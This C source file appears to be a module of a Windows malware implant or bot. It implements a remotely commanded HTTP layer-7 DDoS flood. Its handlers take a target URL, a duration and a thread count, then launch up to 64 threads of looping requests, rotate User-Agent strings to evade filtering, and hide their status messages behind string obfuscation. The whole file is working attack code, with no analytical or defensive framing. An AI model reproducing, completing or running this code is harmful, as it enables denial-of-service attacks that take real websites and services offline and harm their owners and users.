#include "zerin.h"
#include "obf_strings_gen.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <winhttp.h>

#pragma comment(lib, "winhttp.lib")

/* ── DDoS HTTP L7 Flood ────────────────────────────────────────────────
 * cmd_ddos_start: args = [target_url, duration_secs, thread_count, method]
 *   - method: GET, POST, HEAD (default GET)
 *   - Spawns N worker threads, each sends HTTP requests in a tight loop
 *   - Randomized User-Agent per request
 *   - Auto-stops after duration_secs
 *
 * cmd_ddos_stop: Sets global stop flag, waits for threads to finish
 * ─────────────────────────────────────────────────────────────────────── */

/* ── Global state ──────────────────────────────────────────────────── */

#define DDOS_MAX_THREADS 64

typedef struct {
    volatile LONG   running;            /* 1 = active flood */
    volatile LONG   stop_flag;          /* 1 = stop requested */
    volatile LONG   total_requests;     /* total successful requests */
    volatile LONG   total_errors;       /* total errors */
    HANDLE          threads[DDOS_MAX_THREADS];
    HANDLE          watchdog;           /* cleanup watchdog thread */
    int             thread_count;
    DWORD           start_tick;
    DWORD           duration_ms;
} ddos_state_t;

static ddos_state_t g_ddos = {0};

/* ── Forward declarations ──────────────────────────────────────────── */

static DWORD WINAPI ddos_cleanup_watchdog(LPVOID param);

/* ── URL parsing helper ────────────────────────────────────────────── */

typedef struct {
    wchar_t host[256];
    wchar_t path[1024];
    INTERNET_PORT port;
    DWORD flags;            /* WINHTTP_FLAG_SECURE if https */
} parsed_url_t;

static int parse_url(const char *url, parsed_url_t *out) {
    wchar_t wurl[2048];
    int wlen = MultiByteToWideChar(CP_UTF8, 0, url, -1, wurl, 2048);
    if (wlen == 0) return -1;

    URL_COMPONENTS uc;
    memset(&uc, 0, sizeof(uc));
    uc.dwStructSize = sizeof(uc);
    uc.dwHostNameLength  = (DWORD)-1;
    uc.dwUrlPathLength   = (DWORD)-1;

    if (!WinHttpCrackUrl(wurl, 0, 0, &uc))
        return -1;

    /* Copy host */
    int hlen = (int)uc.dwHostNameLength;
    if (hlen >= 256) hlen = 255;
    wcsncpy(out->host, uc.lpszHostName, hlen);
    out->host[hlen] = L'\0';

    /* Copy path */
    if (uc.lpszUrlPath && uc.dwUrlPathLength > 0) {
        int plen = (int)uc.dwUrlPathLength;
        if (plen >= 1024) plen = 1023;
        wcsncpy(out->path, uc.lpszUrlPath, plen);
        out->path[plen] = L'\0';
    } else {
        wcscpy(out->path, L"/");
    }

    out->port = uc.nPort;
    out->flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    return 0;
}

/* ── Random User-Agent ──────────────────────────────────────────────── */

static const wchar_t *USER_AGENTS[] = {
    L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    L"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    L"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    L"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    L"Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
    L"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
};
#define NUM_USER_AGENTS (sizeof(USER_AGENTS) / sizeof(USER_AGENTS[0]))

static const wchar_t *random_ua(void) {
    return USER_AGENTS[rand() % NUM_USER_AGENTS];
}

/* ── Worker thread arguments ───────────────────────────────────────── */

typedef struct {
    parsed_url_t    url;
    wchar_t         method[8];      /* L"GET", L"POST", L"HEAD" */
} ddos_worker_args_t;

/* ── Worker thread ──────────────────────────────────────────────────── */

static DWORD WINAPI ddos_worker(LPVOID param) {
    ddos_worker_args_t *args = (ddos_worker_args_t *)param;

    HINTERNET hSession = WinHttpOpen(
        L"Mozilla/5.0",
        WINHTTP_ACCESS_TYPE_NO_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0
    );
    if (!hSession) {
        free(args);
        return 1;
    }

    /* Timeouts: 5s connect, 5s send, 5s receive */
    WinHttpSetTimeouts(hSession, 5000, 5000, 5000, 5000);

    HINTERNET hConnect = WinHttpConnect(
        hSession,
        args->url.host,
        args->url.port,
        0
    );
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        free(args);
        return 1;
    }

    while (!InterlockedCompareExchange(&g_ddos.stop_flag, 0, 0)) {
        /* Check duration */
        DWORD elapsed = GetTickCount() - g_ddos.start_tick;
        if (elapsed >= g_ddos.duration_ms) {
            InterlockedExchange(&g_ddos.stop_flag, 1);
            break;
        }

        HINTERNET hRequest = WinHttpOpenRequest(
            hConnect,
            args->method,
            args->url.path,
            NULL,
            WINHTTP_NO_REFERER,
            WINHTTP_DEFAULT_ACCEPT_TYPES,
            args->url.flags | WINHTTP_FLAG_BYPASS_PROXY_CACHE
        );
        if (!hRequest) {
            InterlockedIncrement(&g_ddos.total_errors);
            Sleep(1);
            continue;
        }

        /* Set random User-Agent header (proper format: "Header-Name: value") */
        wchar_t ua_header[512];
        _snwprintf(ua_header, 512, L"User-Agent: %s", random_ua());
        WinHttpAddRequestHeaders(
            hRequest,
            ua_header,
            (DWORD)-1,
            WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE
        );

        /* Disable auto redirects for speed */
        DWORD opt = WINHTTP_DISABLE_REDIRECTS;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_DISABLE_FEATURE, &opt, sizeof(opt));

        /* Send and receive (ignore response body) */
        BOOL ok = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                      WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
        if (ok) {
            ok = WinHttpReceiveResponse(hRequest, NULL);
        }

        if (ok) {
            InterlockedIncrement(&g_ddos.total_requests);
        } else {
            InterlockedIncrement(&g_ddos.total_errors);
        }

        WinHttpCloseHandle(hRequest);
    }

    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    free(args);
    return 0;
}

/* ── cmd_ddos_start ─────────────────────────────────────────────────── */

int cmd_ddos_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    /* Atomically claim the running slot (prevents TOCTOU race) */
    if (InterlockedCompareExchange(&g_ddos.running, 1, 0) != 0) {
        char msg_buf[64];
        obf_decrypt_to(OBF_DDOS_ALREADY, msg_buf, sizeof(msg_buf));
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
        return -1;
    }

    /* Parse arguments */
    if (task->num_args < 1 || !task->args[0]) {
        InterlockedExchange(&g_ddos.running, 0);
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("bad args: <url> [duration] [threads] [method]");
        return -1;
    }

    const char *target_url  = task->args[0];
    int duration_secs       = (task->num_args >= 2 && task->args[1]) ? atoi(task->args[1]) : 60;
    int thread_count        = (task->num_args >= 3 && task->args[2]) ? atoi(task->args[2]) : 10;
    const char *method_str  = (task->num_args >= 4 && task->args[3]) ? task->args[3] : "GET";

    /* Validate */
    if (duration_secs < 1)    duration_secs = 1;
    if (duration_secs > 3600) duration_secs = 3600;
    if (thread_count < 1)     thread_count = 1;
    if (thread_count > DDOS_MAX_THREADS) thread_count = DDOS_MAX_THREADS;

    /* Parse URL */
    parsed_url_t url;
    if (parse_url(target_url, &url) != 0) {
        InterlockedExchange(&g_ddos.running, 0);
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("Failed to parse target URL");
        return -1;
    }

    /* Convert method to wide string */
    wchar_t wmethod[8] = L"GET";
    if (_stricmp(method_str, "POST") == 0)      wcscpy(wmethod, L"POST");
    else if (_stricmp(method_str, "HEAD") == 0)  wcscpy(wmethod, L"HEAD");

    /* Initialize state (running is already 1 from CAS above) */
    g_ddos.total_requests = 0;
    g_ddos.total_errors   = 0;
    g_ddos.duration_ms    = (DWORD)duration_secs * 1000;
    g_ddos.thread_count   = thread_count;
    g_ddos.start_tick     = GetTickCount();
    InterlockedExchange(&g_ddos.stop_flag, 0);
    memset(g_ddos.threads, 0, sizeof(g_ddos.threads));

    /* Spawn worker threads */
    for (int i = 0; i < thread_count; i++) {
        ddos_worker_args_t *args = (ddos_worker_args_t *)calloc(1, sizeof(*args));
        if (!args) continue;
        memcpy(&args->url, &url, sizeof(url));
        wcscpy(args->method, wmethod);

        g_ddos.threads[i] = CreateThread(NULL, 0, ddos_worker, args, 0, NULL);
        if (!g_ddos.threads[i]) {
            free(args);
        }
    }

    /* Start a watchdog thread that auto-cleans up after natural expiry */
    g_ddos.watchdog = CreateThread(NULL, 0, ddos_cleanup_watchdog, NULL, 0, NULL);

    {
        char fmt_buf[128];
        obf_decrypt_to(OBF_DDOS_STARTED_FMT, fmt_buf, sizeof(fmt_buf));
        char msg[512];
        snprintf(msg, sizeof(msg), fmt_buf,
                 method_str, target_url, thread_count, duration_secs);
        obf_wipe(fmt_buf, sizeof(fmt_buf));
        result->success = true;
        result->output  = _strdup(msg);
    }
    return 0;
}

/* ── Watchdog: waits for workers to finish, then resets running flag ── */

static DWORD WINAPI ddos_cleanup_watchdog(LPVOID param) {
    (void)param;
    /* Wait for all worker threads to exit */
    for (int i = 0; i < g_ddos.thread_count; i++) {
        if (g_ddos.threads[i]) {
            WaitForSingleObject(g_ddos.threads[i], INFINITE);
            CloseHandle(g_ddos.threads[i]);
            g_ddos.threads[i] = NULL;
        }
    }
    InterlockedExchange(&g_ddos.running, 0);
    return 0;
}

/* ── cmd_ddos_stop ──────────────────────────────────────────────────── */

int cmd_ddos_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task;
    (void)cwd;

    if (!InterlockedCompareExchange(&g_ddos.running, 0, 0)) {
        char msg_buf[64];
        obf_decrypt_to(OBF_DDOS_NOT_RUNNING, msg_buf, sizeof(msg_buf));
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
        return -1;
    }

    /* Signal stop */
    InterlockedExchange(&g_ddos.stop_flag, 1);

    /* Read stats before watchdog resets state */
    LONG reqs   = InterlockedCompareExchange(&g_ddos.total_requests, 0, 0);
    LONG errs   = InterlockedCompareExchange(&g_ddos.total_errors, 0, 0);
    DWORD elapsed = (GetTickCount() - g_ddos.start_tick) / 1000;

    /* Wait for watchdog to finish (it handles closing worker threads) */
    if (g_ddos.watchdog) {
        WaitForSingleObject(g_ddos.watchdog, 30000);
        CloseHandle(g_ddos.watchdog);
        g_ddos.watchdog = NULL;
    }

    {
        char fmt_buf[128];
        obf_decrypt_to(OBF_DDOS_STOPPED_FMT, fmt_buf, sizeof(fmt_buf));
        char msg[512];
        snprintf(msg, sizeof(msg), fmt_buf,
                 (unsigned long)elapsed, reqs, errs,
                 elapsed > 0 ? (double)reqs / (double)elapsed : 0.0);
        obf_wipe(fmt_buf, sizeof(fmt_buf));
        result->success = true;
        result->output  = _strdup(msg);
    }
    return 0;
}
